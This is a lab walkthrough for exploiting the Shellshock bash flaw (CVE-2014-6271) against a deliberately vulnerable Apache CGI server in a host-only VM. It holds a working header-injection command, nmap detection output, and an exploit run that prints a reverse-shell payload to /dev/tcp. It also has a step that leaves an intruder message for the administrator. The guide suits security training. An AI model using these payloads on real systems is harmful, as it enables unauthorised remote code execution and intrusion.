# How to exploit CVE-2014-6271 (shellshock)

## Pre-Requisites

- Powershell 5+ (pre-installed on windows 10 and 11)
- Python 3.12+
- Nmap 7+
- Wireshark 4.4+ (optional)  
  _Note: Only the latter two are hacking tools, and they are perfectly legal._

## Setting up the environment

1. Configure vm to use host-only networking.  
   Go to vm, settings, network adapter, change to host-only

2. Take a snapshot of the vm, so you can restore later easily.

3. Get relevant ip addresses
   - On guest:
     Run `ip addr`, the ip address should be after `inet`, start with `192.168`, and end with a
     subnet mask, such as `/24`. Take note of this mask, as you will need it to find the correct
     host address.

   ```bash
   ethan@Ubuntu:~$ ip addr
   1: lo: <LOOPBACK,UP,LOWER_UP> mtu 65536 qdisc noqueue state UNKNOWN group default qlen 1000
       link/loopback 00:00:00:00:00:00 brd 00:00:00:00:00:00
       inet 127.0.0.1/8 scope host lo
          valid_lft forever preferred_lft forever
       inet6 ::1/128 scope host noprefixroute
          valid_lft forever preferred_lft forever
   2: ens33: <BROADCAST,MULTICAST,UP,LOWER_UP> mtu 1500 qdisc fq_codel state UP group default qlen 1000
       link/ether 00:0c:29:c1:d3:ac brd ff:ff:ff:ff:ff:ff
       altname enp2s1
       inet 192.168.181.128/24 brd 192.168.181.255 scope global dynamic noprefixroute ens33
            ^^^^^^^^^^^^^^^
              USE THIS !!!
          valid_lft 1773sec preferred_lft 1773sec
       inet6 fe80::20c:29ff:fec1:d3ac/64 scope link
          valid_lft forever preferred_lft forever
   ```
   - On host:
     Run `ipconfig`, the ip address will either be under `VMnet 1`, OR `VMnet 8`, look at the
     THIRD field of your ip address, it should be under the same local network; if you don't
     know how to group networks by mask, google it.

   ```pwsh
   PS C:\Users\ruido> ipconfig

    Windows IP Configuration


    Wireless LAN adapter Local Area Connection* 1:

       Media State . . . . . . . . . . . : Media disconnected
       Connection-specific DNS Suffix  . :

    Wireless LAN adapter Local Area Connection* 2:

       Media State . . . . . . . . . . . : Media disconnected
       Connection-specific DNS Suffix  . :

    Wireless LAN adapter Wi-Fi:

       Connection-specific DNS Suffix  . : home
       Link-local IPv6 Address . . . . . : fe80::68c8:5b0a:450a:438a%19
       IPv4 Address. . . . . . . . . . . : 192.168.2.34
       Subnet Mask . . . . . . . . . . . : 255.255.255.0
       Default Gateway . . . . . . . . . : 192.168.2.1

    Ethernet adapter VMware Network Adapter VMnet1:

       Connection-specific DNS Suffix  . :
       Link-local IPv6 Address . . . . . : fe80::7a44:822:bc1f:b151%3
       IPv4 Address. . . . . . . . . . . : 192.168.181.1 <<< USE THIS!!!
       Subnet Mask . . . . . . . . . . . : 255.255.255.0
       Default Gateway . . . . . . . . . :

    Ethernet adapter VMware Network Adapter VMnet8:

       Connection-specific DNS Suffix  . :
       Link-local IPv6 Address . . . . . : fe80::680e:e4a8:74cf:3ece%10
       IPv4 Address. . . . . . . . . . . : 192.168.154.1
       Subnet Mask . . . . . . . . . . . : 255.255.255.0
       Default Gateway . . . . . . . . . :

    Ethernet adapter Bluetooth Network Connection:

       Media State . . . . . . . . . . . : Media disconnected
       Connection-specific DNS Suffix  . :
   ```

   **These IP address will be referenced from now on by `<GUEST_IP>` and `<HOST_IP>`.**

4. Install and set up apache2 on guest

   ```bash
   sudo apt update && sudo apt install -y apache2 build-essential wget
   sudo a2enmod cgid
   sudo a2enconf serve-cgi-bin
   sudo systemctl restart apache2
   sudo mkdir -p /usr/lib/cgi-bin
   ```

5. Install and set up vulnerable bash on guest, you will have to build from source

   ```bash
    cd /tmp
    wget https://ftp.gnu.org/gnu/bash/bash-4.3.tar.gz
    tar xzf bash-4.3.tar.gz
    cd bash-4.3
    ./configure --prefix=/opt/bash-4.3
    make -j"$(nproc)"
    sudo make install
   ```

6. Verify apache2 and vulnerable bash is functional

   ```bash
   env x='() { :;}; echo VULNERABLE' /opt/bash-4.3/bin/bash -c 'echo OK'
   # expected output: VULNERABLE
   # OK

   env x='() { :;}; echo VULNERABLE' /bin/bash -c 'echo OK'
   # expected output: OK only → system is patched
   ```

   ```bash
    sudo tee /usr/lib/cgi-bin/test.sh >/dev/null <<'EOF'
    #!/opt/bash-4.3/bin/bash
    echo "Content-Type: text/plain"
    echo ""
    echo "Hello from CGI"
    EOF
    sudo chmod +x /usr/lib/cgi-bin/test.sh
   ```

   `http://<GUEST_IP>/cgi-bin/test.sh` should print "Hello from CGI"

7. Disable firewall on guest

   ```bash
   sudo ufw status
   sudo ufw disable
   ```

8. Prepare windows attacker

   ```bash
   pip install rich

   # Open firewall to victim
   netsh advfirewall firewall add rule name="Shellshock lab callback" dir=in action=allow protocol=TCP localport=4444
   ```

9. (Optional) Disable WIFI for extra safety

## Discover and Exploit

1. Verify RCE with curl

   ```pwsh
   curl.exe -A '() { :;}; echo; echo; /bin/bash -c id' http://<GUEST_IP>/cgi-bin/test.sh
   ```

   You should get something starting with

   ```text
   uid=33(www-data) gid=33(www-data)...
   ```

2. Discover with nmap, you should get something like this
   ```pwsh
   nmap -p 80 --script http-shellshock --script-args uri=/cgi-bin/test.sh <GUEST_IP>
   ```
   ```pwsh
   PS C:\Users\ethan> nmap -p 80 --script http-shellshock --script-args uri=/cgi-bin/test.sh 192.168.181.128
   Starting Nmap 7.993 ( https://nmap.org ) at 2026-11-01 19:28 -0500
   Nmap scan report for 192.168.181.128
   Host is up (0.00013s latency).

   PORT   STATE SERVICE
   80/tcp open  http
   | http-shellshock:
   |   VULNERABLE:
   |   HTTP Shellshock vulnerability     <<< IMPORTANT BIT !!!
   |     State: VULNERABLE (Exploitable)
   |     IDs:  CVE:CVE-2014-6271
   |       This web application might be affected by the vulnerability known
   |       as Shellshock. It seems the server is executing commands injected
   |       via malicious HTTP headers.
   |
   |     Disclosure date: 2014-09-24
   |     References:
   |       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-6271
   |       https://cve.mitre.org/cgi-bin/cvename.cgi?name=CVE-2014-7169
   |       http://www.openwall.com/lists/oss-security/2014/09/24/10
   |_      http://seclists.org/oss-sec/2014/q3/685
   MAC Address: 00:0C:29:C1:D3:AC (VMware)

   Nmap done: 1 IP address (1 host up) scanned in 4.32 seconds
   ```
3. Execute shellshock script!

   ```pwsh
   python shellshock.py -a <GUEST_IP> -u /cgi-bin/test.sh -r <HOST_IP> -p 4444 -s tcp
   ```

   Expected output:

   ```text
   PS C:\Users\ethan> python shellshock.py -a 192.168.181.128 -u /cgi-bin/test.sh -r 192.168.181.1 -p 4444 -s tcp


   ░██████╗██╗░░██╗███████╗██╗░░░░░██╗░░░░░░██████╗██╗░░██╗░█████╗░░█████╗░██╗░░██╗
   ██╔════╝██║░░██║██╔════╝██║░░░░░██║░░░░░██╔════╝██║░░██║██╔══██╗██╔══██╗██║░██╔╝
   ╚█████╗░███████║█████╗░░██║░░░░░██║░░░░░╚█████╗░███████║██║░░██║██║░░╚═╝█████═╝░
   ░╚═══██╗██╔══██║██╔══╝░░██║░░░░░██║░░░░░░╚═══██╗██╔══██║██║░░██║██║░░██╗██╔═██╗░
   ██████╔╝██║░░██║███████╗███████╗███████╗██████╔╝██║░░██║╚█████╔╝╚█████╔╝██║░╚██╗
   ╚═════╝░╚═╝░░╚═╝╚══════╝╚══════╝╚══════╝╚═════╝░╚═╝░░╚═╝░╚════╝░░╚════╝░╚═╝░░╚═╝
                               *** Exploit by MY7H404 ***


   [+] Attempting to exploit CVE-2014-6271 on 192.168.181.128
   [+] Done!
   [+] We will attempt to connect back to 192.168.181.1 4444
   [+] Done!
   [+] We will use the following shell: () { ignored;};/bin/bash -i >& /dev/tcp/192.168.181.1/4444 0>&1
   [+] Listening on port 4444
   [+] Connection received from
   ('192.168.181.128', 40570)
   bash: cannot set terminal process group (1505): Inappropriate ioctl for device
   bash: no job control in this shell
   www-data@Ubuntu:/usr/lib/cgi-bin$
   ```

   **You now have a functional shell!**

4. Leave a message for the system administrator
   ```bash
   su <ADMIN>
   echo "I was here..." >> ~/Desktop/iwashere.txt
   ```

## Cleaning up

1. Restore windows firewall

   ```pwsh
    netsh advfirewall firewall delete rule name="Shellshock lab callback"
    netsh advfirewall show allprofiles state
    # Should all be on
   ```

2. Restore vm through snapshot  
   Go to the top menu bar, snapshot, restore.
